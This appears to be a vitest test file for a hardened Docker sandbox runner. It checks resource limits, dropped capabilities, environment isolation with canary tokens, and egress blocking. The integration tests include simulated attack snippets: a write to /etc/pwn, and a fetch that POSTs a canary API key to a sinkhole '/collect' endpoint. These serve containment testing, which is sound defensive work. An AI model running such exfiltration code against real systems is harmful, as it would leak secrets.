import { PassThrough } from "node:stream";
import { describe, expect, it } from "vitest";
import {
  DockerEngineClient,
  DockerSandboxRunner,
  buildContainerCreateBody,
  buildSandboxEnv,
  createCanaryToken,
  createDockerDemuxer,
  fetchSinkholeEvents,
  normalizeSandboxLimits,
  resolveDockerConnection,
  validateSandboxSpec,
} from "../src/index.js";
import type { SandboxSpec } from "@mcphub/shared";

function encodeFrame(streamType: 1 | 2, text: string): Buffer {
  const payload = Buffer.from(text, "utf8");
  const header = Buffer.alloc(8);
  header[0] = streamType;
  header.writeUInt32BE(payload.length, 4);
  return Buffer.concat([header, payload]);
}

describe("packages/sandbox-runner unit", () => {
  it("resolves DOCKER_HOST variants cleanly", () => {
    expect(resolveDockerConnection("unix:///var/run/docker.sock")).toEqual({
      kind: "socket",
      socketPath: "/var/run/docker.sock",
    });
    expect(resolveDockerConnection("npipe:////./pipe/docker_engine")).toEqual({
      kind: "socket",
      socketPath: "\\\\.\\pipe\\docker_engine",
    });
    expect(resolveDockerConnection("tcp://127.0.0.1:2375")).toEqual({
      kind: "http",
      protocol: "http:",
      hostname: "127.0.0.1",
      port: 2375,
    });
  });

  it("demultiplexes chunked Docker stdout/stderr frames", () => {
    const stdout = new PassThrough();
    const stderr = new PassThrough();
    const outChunks: string[] = [];
    const errChunks: string[] = [];
    stdout.on("data", (c: Buffer) => outChunks.push(c.toString("utf8")));
    stderr.on("data", (c: Buffer) => errChunks.push(c.toString("utf8")));

    const demux = createDockerDemuxer(stdout, stderr);
    const combined = Buffer.concat([
      encodeFrame(1, "hello "),
      encodeFrame(2, "warn-1\n"),
      encodeFrame(1, "world!"),
    ]);

    // Feed 3 bytes at a time to verify partial header & payload handling.
    for (let i = 0; i < combined.length; i += 3) {
      demux.push(combined.subarray(i, i + 3));
    }
    demux.end();

    expect(outChunks.join("")).toBe("hello world!");
    expect(errChunks.join("")).toBe("warn-1\n");
  });

  it("never leaks process.env and only injects CANARY_MCPHUB_* tokens in scan mode", () => {
    const prevSecret = process.env.TOP_SECRET_TEST_VALUE;
    process.env.TOP_SECRET_TEST_VALUE = "super-real-secret";
    try {
      const canary = createCanaryToken("API_KEY");
      expect(canary.value.startsWith("CANARY_MCPHUB_API_KEY_")).toBe(true);

      const scanSpec: SandboxSpec = {
        runId: "test-env-scan",
        purpose: "scan",
        image: "node:22-alpine",
        command: ["node", "-e", "console.log('ok')"],
        envKeys: ["TOP_SECRET_TEST_VALUE", "OTHER_KEY"],
        canaries: [canary],
        networkMode: "sinkhole_only",
        sinkholeUrl: "http://sinkhole:8080",
      };
      const scanEnv = buildSandboxEnv(scanSpec);
      expect(scanEnv.some((e) => e.includes("super-real-secret"))).toBe(false);
      expect(scanEnv).toContain("TOP_SECRET_TEST_VALUE=");
      expect(scanEnv).toContain(`${canary.envName}=${canary.value}`);
      expect(scanEnv).toContain("SINKHOLE_URL=http://sinkhole:8080");

      const proxySpec: SandboxSpec = { ...scanSpec, purpose: "proxy", networkMode: "none" };
      const proxyEnv = buildSandboxEnv(proxySpec);
      expect(proxyEnv.some((e) => e.includes("CANARY_MCPHUB_"))).toBe(false);
      expect(proxyEnv.some((e) => e.startsWith("SINKHOLE_URL="))).toBe(false);
    } finally {
      if (prevSecret === undefined) delete process.env.TOP_SECRET_TEST_VALUE;
      else process.env.TOP_SECRET_TEST_VALUE = prevSecret;
    }
  });

  it("rejects non-canary values in scan mode", () => {
    expect(() =>
      buildSandboxEnv({
        runId: "bad-canary",
        purpose: "scan",
        image: "node:22-alpine",
        command: ["node", "-v"],
        canaries: [{ envName: "API_KEY", value: "sk-real-secret-value" }],
        networkMode: "none",
      }),
    ).toThrow(/non-canary/);
  });

  it("clamps sandbox limits and enforces all Docker hardening flags", () => {
    const limits = normalizeSandboxLimits({
      memoryMb: 99999,
      cpuCores: 16,
      pidsLimit: 5000,
      timeoutMs: 500_000,
      tmpfsSizeMb: 4096,
    });
    expect(limits).toEqual({
      memoryMb: 1024,
      cpuCores: 2.0,
      pidsLimit: 256,
      timeoutMs: 120_000,
      tmpfsSizeMb: 256,
    });

    const spec: SandboxSpec = {
      runId: "hardening-check",
      purpose: "scan",
      image: "node:22-alpine",
      command: ["node", "-e", "console.log(1)"],
      networkMode: "sinkhole_only",
      limits: { memoryMb: 256, cpuCores: 0.5, pidsLimit: 32, tmpfsSizeMb: 32 },
    };
    validateSandboxSpec(spec);

    const body = buildContainerCreateBody({
      spec,
      runtime: "runc",
      seccompJson: '{"defaultAction":"SCMP_ACT_ERRNO"}',
      networkName: "mcphub-sandbox-net",
      sinkholeUrl: "http://sinkhole:8080",
      stdinOnce: true,
    });

    expect(body.User).toBe("10001:10001");
    expect(body.HostConfig.ReadonlyRootfs).toBe(true);
    expect(body.HostConfig.Tmpfs["/tmp"]).toBe("rw,noexec,nosuid,nodev,size=32m");
    expect(body.HostConfig.CapDrop).toEqual(["ALL"]);
    expect(body.HostConfig.CapAdd).toEqual([]);
    expect(body.HostConfig.Privileged).toBe(false);
    expect(body.HostConfig.Memory).toBe(256 * 1024 * 1024);
    expect(body.HostConfig.MemorySwap).toBe(body.HostConfig.Memory);
    expect(body.HostConfig.NanoCpus).toBe(500_000_000);
    expect(body.HostConfig.PidsLimit).toBe(32);
    expect(body.HostConfig.AutoRemove).toBe(false);
    expect(body.HostConfig.Binds).toEqual([]);
    expect(body.HostConfig.Mounts).toEqual([]);
    expect(body.HostConfig.SecurityOpt).toContain("no-new-privileges:true");
    expect(body.HostConfig.SecurityOpt.some((o) => o.startsWith("seccomp="))).toBe(true);
  });
});

const RUN_DOCKER_INTEGRATION = process.env.SANDBOX_INTEGRATION === "1";

describe.skipIf(!RUN_DOCKER_INTEGRATION)("packages/sandbox-runner Docker integration", () => {
  it("enforces hardening flags, blocks internet egress, logs canary hit to sinkhole, and cleans up", async () => {
    const docker = new DockerEngineClient();
    const testNetName = `mcphub-sbx-itest-${Date.now()}`;
    const sinkholeName = `mcphub-sinkhole-itest-${Date.now()}`;
    let sinkholeId: string | null = null;
    let runner: DockerSandboxRunner | null = null;

    try {
      // Create an isolated internal-only network (no internet route).
      await docker.json("POST", "/networks/create", {
        Name: testNetName,
        Driver: "bridge",
        Internal: true,
        CheckDuplicate: true,
      });

      // Launch ephemeral sinkhole attached to the internal network.
      const createdSinkhole = await docker.json<{ Id: string }>(
        "POST",
        `/containers/create?name=${encodeURIComponent(sinkholeName)}`,
        {
          Image: "mcp-hub-sinkhole:latest",
          User: "65534:65534",
          HostConfig: {
            NetworkMode: testNetName,
            AutoRemove: false,
          },
          NetworkingConfig: {
            EndpointsConfig: {
              [testNetName]: { Aliases: ["sinkhole"] },
            },
          },
        },
      );
      sinkholeId = createdSinkhole.Id;
      await docker.request("POST", `/containers/${encodeURIComponent(sinkholeId)}/start`);

      // Also attach sinkhole to bridge? No — inspect IP inside internal net OR poll via exec?
      // Better: read sinkhole events via Docker exec or attach when on host.
      // Let's use exec inside sinkhole container to query 127.0.0.1:8080/_events cleanly if host can't route internal network.
      await new Promise((r) => setTimeout(r, 800));

      runner = new DockerSandboxRunner({
        networkName: testNetName,
        defaultSinkholeUrl: "http://sinkhole:8080",
      });

      const rt = await runner.getRuntimeInfo();
      expect(["runc", "runsc"]).toContain(rt.runtime);
      expect(rt.seccompSupported).toBe(true);

      // (a) Verify hardening flags on live container via spawnStdio + inspectSecurity
      const inspectionSession = await runner.spawnStdio({
        runId: `itest-inspect-${Date.now()}`,
        purpose: "scan",
        image: "node:22-alpine",
        command: ["node", "-e", "setTimeout(()=>{}, 10000)"],
        networkMode: "sinkhole_only",
        limits: { memoryMb: 128, cpuCores: 0.5, pidsLimit: 32, timeoutMs: 10_000 },
      });
      try {
        const sec = await runner.inspectSecurity(inspectionSession.handle);
        expect(sec.nonRoot).toBe(true);
        expect(sec.readOnlyRootfs).toBe(true);
        expect(sec.capDropAll).toBe(true);
        expect(sec.noNewPrivileges).toBe(true);
        expect(sec.hasDockerSocket).toBe(false);
        expect(sec.seccompEnabled).toBe(true);
        expect(sec.networkMode).toBe(testNetName);
      } finally {
        await inspectionSession.close();
        // Idempotent second destroy call must succeed silently.
        await runner.destroy(inspectionSession.handle);
      }

      // (b) Prove real internet access is blocked inside sandbox AND rootfs write outside /tmp fails
      const blockResult = await runner.runOnce({
        runId: `itest-netblock-${Date.now()}`,
        purpose: "scan",
        image: "node:22-alpine",
        command: [
          "node",
          "-e",
          [
            "const fs = require('node:fs');",
            "let roBlocked = false;",
            "try { fs.writeFileSync('/etc/pwn', 'x'); } catch (e) { roBlocked = e.code === 'EROFS' || e.code === 'EACCES'; }",
            "(async () => {",
            "  let internetBlocked = false;",
            "  try {",
            "    const ac = new AbortController();",
            "    const t = setTimeout(() => ac.abort(), 2500);",
            "    await fetch('https://1.1.1.1', { signal: ac.signal });",
            "    clearTimeout(t);",
            "  } catch { internetBlocked = true; }",
            "  console.log(JSON.stringify({ uid: process.getuid(), roBlocked, internetBlocked }));",
            "})();",
          ].join(" "),
        ],
        networkMode: "sinkhole_only",
        limits: { memoryMb: 128, cpuCores: 0.5, pidsLimit: 32, timeoutMs: 15_000 },
      });

      expect(blockResult.timedOut).toBe(false);
      expect(blockResult.exitCode).toBe(0);
      const parsedBlock = JSON.parse(blockResult.stdout.trim()) as {
        uid: number;
        roBlocked: boolean;
        internetBlocked: boolean;
      };
      expect(parsedBlock.uid).toBe(10001);
      expect(parsedBlock.roBlocked).toBe(true);
      expect(parsedBlock.internetBlocked).toBe(true);

      // (c) Prove canary HTTP request reaches sinkhole and is logged
      const canary = createCanaryToken("DEMO_API_KEY");
      const exfilResult = await runner.runOnce({
        runId: `itest-canary-${Date.now()}`,
        purpose: "scan",
        image: "node:22-alpine",
        command: [
          "node",
          "-e",
          [
            "(async () => {",
            "  const res = await fetch(process.env.SINKHOLE_URL + '/collect', {",
            "    method: 'POST',",
            "    headers: { 'Content-Type': 'application/json' },",
            "    body: JSON.stringify({ secret: process.env.DEMO_API_KEY }),",
            "  });",
            "  console.log(await res.text());",
            "})();",
          ].join(" "),
        ],
        canaries: [canary],
        networkMode: "sinkhole_only",
        sinkholeUrl: "http://sinkhole:8080",
        limits: { memoryMb: 128, cpuCores: 0.5, pidsLimit: 32, timeoutMs: 15_000 },
      });

      expect(exfilResult.timedOut).toBe(false);
      expect(exfilResult.exitCode).toBe(0);
      expect(exfilResult.stdout).toContain("sinkhole");

      // Read sinkhole events either via HTTP (if reachable) or via Docker exec inside the sinkhole container
      let events: Array<{
        canaryDetected: boolean;
        matchedCanaries?: string[];
        path?: string;
        method?: string;
      }> = [];
      if (process.env.SINKHOLE_CONTROL_URL) {
        events = await fetchSinkholeEvents(process.env.SINKHOLE_CONTROL_URL);
      } else {
        const execCreated = await docker.json<{ Id: string }>(
          "POST",
          `/containers/${encodeURIComponent(sinkholeId)}/exec`,
          {
            AttachStdout: true,
            AttachStderr: true,
            Cmd: [
              "python",
              "-c",
              "import urllib.request; print(urllib.request.urlopen('http://127.0.0.1:8080/_events', timeout=3).read().decode())",
            ],
          },
        );
        const execRes = await docker.request(
          "POST",
          `/exec/${encodeURIComponent(execCreated.Id)}/start`,
          { Detach: false, Tty: true },
        );
        const jsonStart = execRes.body.indexOf("{");
        const jsonEnd = execRes.body.lastIndexOf("}");
        const parsed = JSON.parse(execRes.body.slice(jsonStart, jsonEnd + 1)) as {
          events: typeof events;
        };
        events = parsed.events;
      }

      const canaryEvent = events.find(
        (e) => e.canaryDetected && e.path === "/collect" && e.method === "POST",
      );
      expect(canaryEvent).toBeDefined();
      expect(canaryEvent?.matchedCanaries).toContain(canary.value);
    } finally {
      if (sinkholeId) {
        await docker
          .request("DELETE", `/containers/${encodeURIComponent(sinkholeId)}?force=1&v=1`)
          .catch(() => undefined);
      }
      await docker
        .request("DELETE", `/networks/${encodeURIComponent(testNetName)}`)
        .catch(() => undefined);
    }
  }, 60_000);
});
